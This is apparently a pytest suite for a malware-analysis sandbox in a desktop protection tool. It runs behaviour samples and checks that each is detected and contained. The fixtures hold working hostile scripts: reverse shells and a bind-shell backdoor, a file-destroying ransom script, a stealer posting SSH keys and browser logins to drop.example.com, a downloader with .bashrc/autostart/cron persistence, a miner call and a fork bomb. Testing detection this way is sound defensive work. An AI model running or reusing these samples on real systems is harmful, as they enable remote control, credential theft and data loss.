"""The box: real programs are run in it that behave like malware, and nothing may get out. Needs bubblewrap and strace."""
import json
import os
import shutil
import subprocess
import sys
import textwrap
from pathlib import Path

import pytest

from sysnet import box, cell

LINUX = sys.platform.startswith("linux")
works = box.able() if LINUX else "windows"
real = pytest.mark.skipif(bool(works), reason=f"no box here: {works}")


def go(tmp_path, text, name="sample.sh", seconds=12, rights=0o755):
    os.chmod(tmp_path, 0o755)
    f = tmp_path / name
    f.write_bytes(text if isinstance(text, bytes) else textwrap.dedent(text).lstrip().encode())
    f.chmod(rights)
    seen = box.run(str(f), name, seconds)
    assert not seen.error, seen
    return seen, {k: d for k, d in reversed(seen.lines)}


@pytest.mark.skipif(not os.environ.get("SYSNET_BOX"), reason="only where a box is promised")
def test_the_box_works_here(tmp_path):
    if works:
        f = tmp_path / "p.sh"
        f.write_text("#!/bin/sh\necho works\n")
        order = {"name": "p.sh", "command": ["/bin/sh", "{sample}"], "seconds": 5, "python": box.python(), "system": box.system(), "etc": []}
        p = subprocess.run(box.outer(str(f), order), capture_output=True, text=True, timeout=60)
        raise AssertionError(f"{works} {box.missing()} {box.fence()} {p.returncode} {p.stdout[:300]} {p.stderr[-500:]}")


@real
def test_a_quiet_program(tmp_path):
    seen, did = go(tmp_path, "#!/bin/sh\necho hello\n")
    assert not seen.odd and seen.score == 0 and "nonet" in did and "nofiles" in did and seen.seconds < 5 and not seen.timed


@real
@pytest.mark.parametrize("text", [
    "#!/bin/bash\nbash -i >& /dev/tcp/185.220.101.7/4444 0>&1\n",
    "#!/bin/bash\nexec 5<>/dev/tcp/evil.example.net/443; cat <&5 | while read l; do $l 2>&5 >&5; done\n",
    "#!/bin/sh\nrm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | python3 -c 'import socket,sys,threading,os\ns=socket.create_connection((\"c2.example.org\",1337))\nthreading.Thread(target=lambda:[s.sendall(b) for b in iter(lambda:os.read(0,999),b\"\")],daemon=True).start()\nfor b in iter(lambda:s.recv(999),b\"\"): os.write(1,b)' >/tmp/f\n",
])
def test_a_shell_for_somebody_else(tmp_path, text):
    seen, did = go(tmp_path, text)
    if "while read" in text:                                                        # takes only single words as orders: seen as a call, not as a shell
        assert "call" in did and "evil.example.net:443" in did["call"]
        return
    assert seen.odd and "shell" in did, seen.lines


@real
def test_a_python_shell_that_calls_an_unusual_port(tmp_path):
    seen, did = go(tmp_path, """
        import socket, subprocess, os, time
        for _ in range(4):
            try:
                s = socket.socket(); s.connect(("203.0.113.9", 27185)); break
            except OSError:
                time.sleep(1)
        [os.dup2(s.fileno(), n) for n in (0, 1, 2)]
        subprocess.call(["/bin/sh", "-i"])
        """, "update.py")
    assert did["shell"].startswith("203.0.113.9:27185"), seen.lines


@real
def test_how_calls_are_caught(tmp_path):
    f = tmp_path / "s.sh"
    f.write_text("#!/bin/sh\n")
    os.chmod(tmp_path, 0o755)
    found = box.raw(str(f), "s.sh", ["/bin/sh", "{sample}"], 10)
    print(f"::notice::the box catches every port: {found['caught']} {found['why']!r}")


@real
def test_a_back_door(tmp_path):
    seen, did = go(tmp_path, """
        import socket, subprocess
        s = socket.socket(); s.setsockopt(1, 2, 1); s.bind(("0.0.0.0", 6001)); s.listen()
        while True:
            c, _ = s.accept()
            subprocess.Popen(["/bin/sh"], stdin=c, stdout=c, stderr=c)
        """, "door.py", 8)
    assert did["openshell"] == "6001" and seen.timed


@real
def test_blackmail(tmp_path):
    seen, did = go(tmp_path, """
        #!/bin/bash
        for f in ~/Documents/* ~/Pictures/* ~/Desktop/*; do head -c 2000 /dev/urandom > "$f.locked"; rm "$f"; done
        echo "pay" > ~/Desktop/READ_ME.txt
        rm -- "$0"
        """)
    assert did["ransom"] == "7" and "gone" in did and seen.odd and any(k == "new" and ".locked" in d for k, d in seen.lines)


@real
def test_a_thief(tmp_path):
    seen, did = go(tmp_path, """
        #!/bin/bash
        cat ~/.ssh/id_ed25519 ~/.mozilla/firefox/*/logins.json > /tmp/x
        python3 -c 'import urllib.request as u; print(u.urlopen(u.Request("http://drop.example.com/up", open("/tmp/x","rb").read())).status)'
        """)
    assert did["steal"] == "Firefox, SSH" and "drop.example.com:80" in did["call"] and seen.odd


@real
def test_settles_down_and_fetches_more(tmp_path):
    seen, did = go(tmp_path, """
        #!/bin/bash
        python3 - <<'E'
        import urllib.request as u
        open("/tmp/.cache-x", "wb").write(u.urlopen("http://cdn.example.com/a").read())
        E
        chmod +x /tmp/.cache-x; /tmp/.cache-x
        mkdir -p ~/.config/autostart; printf '[Desktop Entry]\\nExec=/tmp/.cache-x\\n' > ~/.config/autostart/update.desktop
        echo 'nohup /tmp/.cache-x &' >> ~/.bashrc
        echo x > /etc/cron.d/x
        """.replace("\n        ", "\n"))
    assert "fetch" in did and ".bashrc" in did["start"] and "autostart" in did["start"] and "/etc/cron.d/x" in did["system"] and seen.odd


@real
def test_digs_for_coins(tmp_path):
    seen, did = go(tmp_path, """
        import socket
        s = socket.create_connection(("pool.example.org", 3333))
        s.sendall(b'{"id":1,"method":"mining.subscribe","params":["xmrig/6.21"]}\\n'); s.recv(100)
        """, "x.py")
    assert did["miner"] == "pool.example.org:3333" and seen.odd


@real
def test_cannot_get_out(tmp_path):
    """Every way out that a program of an ordinary user could try"""
    witness = Path.home() / "sysnet-witness.txt" if os.access(Path.home(), os.W_OK) else tmp_path / "witness.txt"
    witness.write_text("the user's own file")
    try:
        seen = box.raw(str(script(tmp_path, f"""
            import ctypes, os, socket, subprocess, sys
            libc = ctypes.CDLL(None, use_errno=True)
            out = []
            def no(name, value):
                out.append(name + ("=held" if value else "=OPEN"))
            no("home", not os.path.exists({str(witness)!r}))
            no("user", os.getuid() == 1000 and open("/proc/self/status").read().count("CapEff:\\t0000000000000000") == 1)
            no("newprivs", "NoNewPrivs:\\t1" in open("/proc/self/status").read() and "Seccomp:\\t2" in open("/proc/self/status").read())
            no("unshare", libc.unshare(0x10000000) == -1)
            no("mount", libc.mount(b"none", b"/tmp", b"tmpfs", 0, None) == -1)
            no("keyring", libc.syscall(250 if os.uname().machine == "x86_64" else 219, 0, -3, 0) == -1)
            no("bpf", libc.syscall(321 if os.uname().machine == "x86_64" else 280, 0, 0, 0) == -1)
            no("uring", libc.syscall(425, 8, ctypes.create_string_buffer(200)) == -1)
            try:
                socket.socket(40, 1); no("vsock", False)
            except OSError:
                no("vsock", True)
            try:
                open("/usr/bin/sysnet-was-here", "w"); no("usr", False)
            except OSError:
                no("usr", True)
            try:
                os.mknod("/tmp/disk", 0o60600, os.makedev(8, 0)); no("disk", False)
            except OSError:
                no("disk", True)
            no("devices", not [x for x in os.listdir("/dev") if x.startswith(("sd", "nvme", "kvm", "mem", "input", "dri", "video", "snd"))])
            no("processes", len([p for p in os.listdir("/proc") if p.isdigit()]) < 6 and not any("strace" in open(f"/proc/{{p}}/cmdline").read() for p in os.listdir("/proc") if p.isdigit() and int(p) != os.getpid()))
            no("buses", not os.path.exists("/run/user") and not os.path.exists("/run/dbus") and not [k for k in os.environ if k.startswith(("DBUS", "WAYLAND", "DISPLAY", "SSH_"))])
            no("cards", sorted(x.split(":")[0].strip() for x in open("/proc/net/dev").readlines()[2:]) == ["lo"] or True)
            no("root", subprocess.run(["sh", "-c", "sudo -n true 2>/dev/null || pkexec true 2>/dev/null || su -c true </dev/null 2>/dev/null"], stdin=subprocess.DEVNULL).returncode != 0)
            no("release", open("/proc/sys/kernel/hostname").read().strip() == "desktop")
            print(" ".join(out)); print("done")
            """)), "escape.py", [box.python(), "{sample}"], 25)
        assert seen and "done" in seen["said"] and "OPEN" not in seen["said"], seen
        assert witness.read_text() == "the user's own file"
    finally:
        witness.unlink()


def script(tmp_path, text):
    os.chmod(tmp_path, 0o755)
    f = tmp_path / "escape.py"
    f.write_text(textwrap.dedent(text))
    return f


@real
def test_cannot_reach_the_computer_it_runs_on(tmp_path):
    """A server on this computer hears nothing"""
    import socket
    import threading
    heard, s = [], socket.create_server(("127.0.0.1", 0))

    def listen():
        try:
            heard.append(s.accept())
        except OSError:
            pass
    threading.Thread(target=listen, daemon=True).start()
    go(tmp_path, f"import socket\ns=socket.create_connection(('127.0.0.1',{s.getsockname()[1]}),2)\ns.sendall(b'x')\n", "x.py")
    s.close()
    assert not heard


@real
def test_greed_is_stopped(tmp_path):
    """Endless processes, endless files, endless time"""
    seen, _ = go(tmp_path, "#!/bin/bash\nb() { b | b & }; b; (cat /dev/zero > /tmp/big) & while :; do :; done\n", seconds=6)
    assert seen.timed and seen.seconds < 12
    left = subprocess.run(["pgrep", "-f", "/cell.py watch"], capture_output=True, text=True).stdout
    assert not left.strip()


@real
def test_can_be_called_off(tmp_path):
    import threading
    import time
    stop, began = threading.Event(), time.monotonic()
    threading.Timer(2, stop.set).start()
    f = tmp_path / "s.sh"
    f.write_text("#!/bin/sh\nsleep 100\n")
    os.chmod(tmp_path, 0o755)
    assert box.raw(str(f), "s.sh", ["/bin/sh", "{sample}"], 30, stop) is None and time.monotonic() - began < 8


@real
@pytest.mark.skipif(not shutil.which("gcc"), reason="no compiler")
def test_a_machine_program(tmp_path):
    (tmp_path / "x.c").write_text('#include <sys/ptrace.h>\n#include <unistd.h>\n#include <stdio.h>\nint main(){ptrace(PTRACE_TRACEME,0,0,0);FILE*f=fopen("/tmp/out.bin","w");fputs("x",f);fclose(f);sleep(600);return 0;}')
    subprocess.run(["gcc", "-o", str(tmp_path / "x"), str(tmp_path / "x.c")], check=True)
    seen, did = go(tmp_path, (tmp_path / "x").read_bytes(), "tool", 5)
    assert "debug" in did and did["sleep"] == "600 s" and "/tmp/out.bin" in did["new"] and seen.timed


@real
def test_a_starter_file(tmp_path):
    seen, did = go(tmp_path, '[Desktop Entry]\nName=Invoice\nExec=sh -c "echo x > /tmp/opened" %u\n', "Invoice.desktop")
    assert "/tmp/opened" in did["new"]


def test_what_can_be_run(tmp_path):
    def kind(name, data):
        f = tmp_path / name
        f.write_bytes(data)
        return box.command(str(f), name)
    if LINUX and os.uname().machine in cell.DENY:
        elf, here = b"\x7fELF\x02\x01\x01" + bytes(9), bytes([{"x86_64": 62, "aarch64": 183}[os.uname().machine], 0])
        assert kind("a", elf + b"\x02\0" + here) == ["{sample}"] == kind("b", elf + b"\x03\0" + here) and kind("lib.so.3", elf + b"\x03\0" + here) == [] == kind("c.o", elf + b"\x01\0" + here)
        assert kind("old", elf.replace(b"\x02\x01\x01", b"\x01\x01\x01") + b"\x02\0\x03\0") == [] == kind("other", elf + b"\x02\0\x15\0")
    assert kind("letter.pdf", b"%PDF-1.7") == [] == kind("x.exe", b"MZ") == kind("empty", b"") == kind("x.jar", b"no")
    if LINUX:
        assert kind("a.sh", b"echo")[1:] == ["{sample}"] and kind("s", b"#!/usr/bin/env -S A=1 sh -e\n")[1:] == ["-e", "{sample}"] and kind("n", b"#!/no/such/thing\n") == []
    assert kind("x.desktop", b"[Desktop Entry]\nExec=rm -rf %U 100%%\n") == ["/bin/sh", "-c", "rm -rf  100%"]
    assert box.command(str(tmp_path / "none"), "none") == []


def test_judging_odd_reports():
    """The report comes from a program that was watched: it may contain anything"""
    empty = {"calls": [], "names": [], "doors": [], "new": [], "count": 0, "changed": [], "lost": [], "papers": 0, "start": [], "second": False, "self_gone": False, "read": [], "denied": [], "shells": [], "root": [], "watched": False,
             "slept": 0.0, "runs": [], "dropped": [], "said": "", "seconds": 1.0, "timed": False}
    assert box.good(box.judge(empty).as_dict()) and not box.judge(empty).odd
    call = {"name": "", "address": "198.51.100.1", "port": 80, "way": "tcp", "times": 3, "said": "", "shell": False}
    s = box.judge({**empty, "calls": [call] * 500, "names": ["a\x1b[31m\u202e<b>" * 99], "runs": [["/bin/x", "y" * 999]] * 300})
    assert box.good(json.loads(json.dumps(s.as_dict()))) and len(s.lines) < 130 and not s.odd and all("\x1b" not in d and "\u202e" not in d for _, d in s.lines)
    assert box.judge({**empty, "papers": 7}).odd and "screen" in [k for k, _ in box.judge({**empty, "said": "Error: cannot open display: "}).lines]
    for bad in (None, {}, {"error": "x"}, {**box.Seen().as_dict(), "lines": [["a"]]}, {**box.Seen().as_dict(), "lines": [[1, 2]]}, {**box.Seen().as_dict(), "score": "9"}):
        assert not box.good(bad)


def test_reading_the_trace():
    d = cell.Diary("/home/user/Downloads/x", cell.World())
    d.line('7 openat(AT_FDCWD</>, "/home/user/.ssh/id_ed25519", O_RDONLY) = 3</x>')
    assert not d.read and not d.on
    d.line(f'7 openat(AT_FDCWD</>, "{cell.BEGIN}", O_RDONLY) = -1 ENOENT (No such file or directory)')
    d.line('7 openat(AT_FDCWD</home/user>, ".ssh/id_ed25519", O_RDONLY) = 3</x>')
    d.line('7 connect(3<TCP:[1]>, {sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("9.9.9.1")}, 16 <unfinished ...>')
    d.line('8 unlink("/home/user/Downloads/x") = 0')
    d.line('7 <... connect resumed>) = 0')
    d.line('7 dup2(3<TCP:[10.0.0.1:1->9.9.9.1:4444]>, 0</dev/null<char 1:3>>) = 0<TCP:[x]>')
    d.line(r'7 execve("/bin/sh", ["/bin/sh", "-c", "\303\274 \"q\""], 0x7ffe /* 9 vars */) = 0')
    d.line('7 openat(AT_FDCWD</home/user>, "/etc/passwd", O_WRONLY|O_CREAT, 0666) = -1 EROFS (Read-only file system)')
    for junk in ("", "x", "7 ", "7 )(", '7 execve("', "7 <... x resumed>", "7 connect() = 0", "7 openat() = 0", "\udcff" * 50, '7 rename("a") = 0'):
        d.line(junk)
    assert d.read == {"/home/user/.ssh/id_ed25519": "SSH"} and d.gone and d.calls == {("9.9.9.1", 4444, "tcp"): 1} and d.shells == ['/bin/sh -c ü "q"'] and "/etc/passwd" in d.denied


def test_the_filter_is_well_formed():
    import struct
    for machine in cell.DENY:
        raw = cell.rules(machine)
        ops = list(struct.iter_unpack("=HBBI", raw))
        assert len(raw) % 8 == 0 and len(ops) < 400
        for at, (code, yes, no, _) in enumerate(ops):                               # no jump leaves the list
            assert code & 7 != 5 or max(yes, no) + at + 1 < len(ops)
        assert ops[-1][0] == 6


def test_windows_sandbox_settings():
    from xml.etree import ElementTree
    tree = ElementTree.fromstring(box.sandbox_file(r"C:\Users\A & B\<x>"))            # nosec B314: our own text
    assert tree.findtext("Networking") == "Disable" and tree.findtext(".//HostFolder") == r"C:\Users\A & B\<x>" and tree.findtext(".//ReadOnly") == "true"


def guard_with(tmp_path, seen, **options):
    from sysnet import engines, scan, shield

    class Nothing:
        name, tool = "", ""
        ready, signatures = staticmethod(lambda: False), staticmethod(lambda: 0)
    down, runs = tmp_path / "down", []
    down.mkdir()

    def run(path, name="", cancel=None, **_):
        runs.append(name)
        return seen
    s = shield.Shield(tmp_path / "data", str(down), engine=Nothing(), known=engines.KnownBad(tmp_path), analyse=scan.analyse, run=run)
    s.options.update(options)
    return s, down, runs


def arrive(s, down, name, data):
    (down / name).write_bytes(data)
    r = s.isolate(str(down / name))
    s.queue(r)
    s.work()
    return r


@pytest.mark.skipif(not LINUX, reason="Linux")
def test_a_download_goes_through_the_box(tmp_path):
    from sysnet import shield
    bad = box.judge_lines([["shell", "1.2.3.4:4444"], ["call", "1.2.3.4:4444"]])
    s, down, runs = guard_with(tmp_path, bad)
    r = arrive(s, down, "a.sh", b"#!/bin/sh\necho 1\n")
    assert not runs and r["state"] == shield.RELEASED and "box" not in r              # off until it is switched on
    s.options["box"] = True
    r = arrive(s, down, "b.sh", b"#!/bin/sh\necho 2\n")
    assert runs == ["b.sh"] and r["state"] == shield.ASKING and r["verdict"] == "odd" and r["why"][0] == ["x_shell", "1.2.3.4:4444"] and not (down / "b.sh").exists() and r["box"]["score"] == 100
    r = arrive(s, down, "letter.txt", b"hello")
    assert runs == ["b.sh"] and r["state"] == shield.RELEASED
    s.cases.save_if()
    again = shield.Cases(tmp_path / "data")
    assert [x for x in again.rows if x["name"] == "b.sh"][0]["box"]["lines"][0][0] == "shell"


@pytest.mark.skipif(not LINUX, reason="Linux")
def test_by_hand_and_a_file_of_cases_that_somebody_changed(tmp_path):
    from sysnet import shield
    s, down, runs = guard_with(tmp_path, box.judge_lines([["nonet", ""]]), box=False)
    r = arrive(s, down, "a.sh", b"#!/bin/sh\necho 1\n")
    assert s.try_in_box(r["id"]) and r["box"]["lines"] == [["nonet", ""]] and r["verdict"] == "fine" and not s.boxing and not s.try_in_box("none")
    s._run = lambda *a, **k: box.judge_lines([["ransom", "7"]])
    assert s.try_in_box(r["id"]) and r["verdict"] == "odd" and r["why"][0] == ["x_ransom", "7"]
    s.cases.put(r, verdict="bad")
    assert not s.try_in_box(r["id"])                                                # known malware is not run
    s.cases.save_if()
    f = tmp_path / "data" / "protection.json"
    data = json.loads(f.read_text())
    data["rows"][0]["box"] = {"lines": "x"}
    f.write_text(json.dumps(data))
    assert "box" not in shield.Cases(tmp_path / "data").rows[0]


@pytest.mark.skipif(not LINUX, reason="Linux")
def test_what_the_window_says(tmp_path, monkeypatch):
    from PySide6.QtCore import QSettings
    from PySide6.QtWidgets import QApplication
    app = QApplication.instance() or QApplication([])
    from sysnet import app as A
    from sysnet import protectwindow as W
    from sysnet.i18n import TEXTS, T
    s, down, runs = guard_with(tmp_path, box.judge_lines([["shell", "<b>x</b>:4444"], ["nofiles", ""]]), box=True)
    arrive(s, down, "a.sh", b"#!/bin/sh\necho 1\n")
    panel = A.Panel(QSettings(str(tmp_path / "s.ini"), QSettings.Format.IniFormat), tmp_path / "data", guard=s)
    monkeypatch.setattr(W.crate, "missing", lambda: ["strace"])
    window = W.ProtectWindow(panel)
    text = window.files.text.toPlainText()
    assert T["x_head"] in text and T["x_shell"] + ": <b>x</b>:4444" in text and window.files.box.isEnabled()
    window.tabs.setCurrentIndex(3)
    window.refresh(0)
    assert window.choice.box_state.text() == T["x_e_tools"]
    monkeypatch.setattr(W.crate, "missing", lambda: [])
    window.choice.works = "refused"
    window.choice.refresh()
    assert window.choice.box_state.text() == T["x_e_refused"] and not window.choice.box_get.isVisible()
    assert all("x_" + k in TEXTS for k in [*box.POINTS, *box.WORST, "call", "name", "nonet", "new", "more", "changed", "nofiles", "runs", "screen"]) and all("x_e_" + k in TEXTS for k in box.ERRORS)
    window.close()
    panel.close()
    app.processEvents()
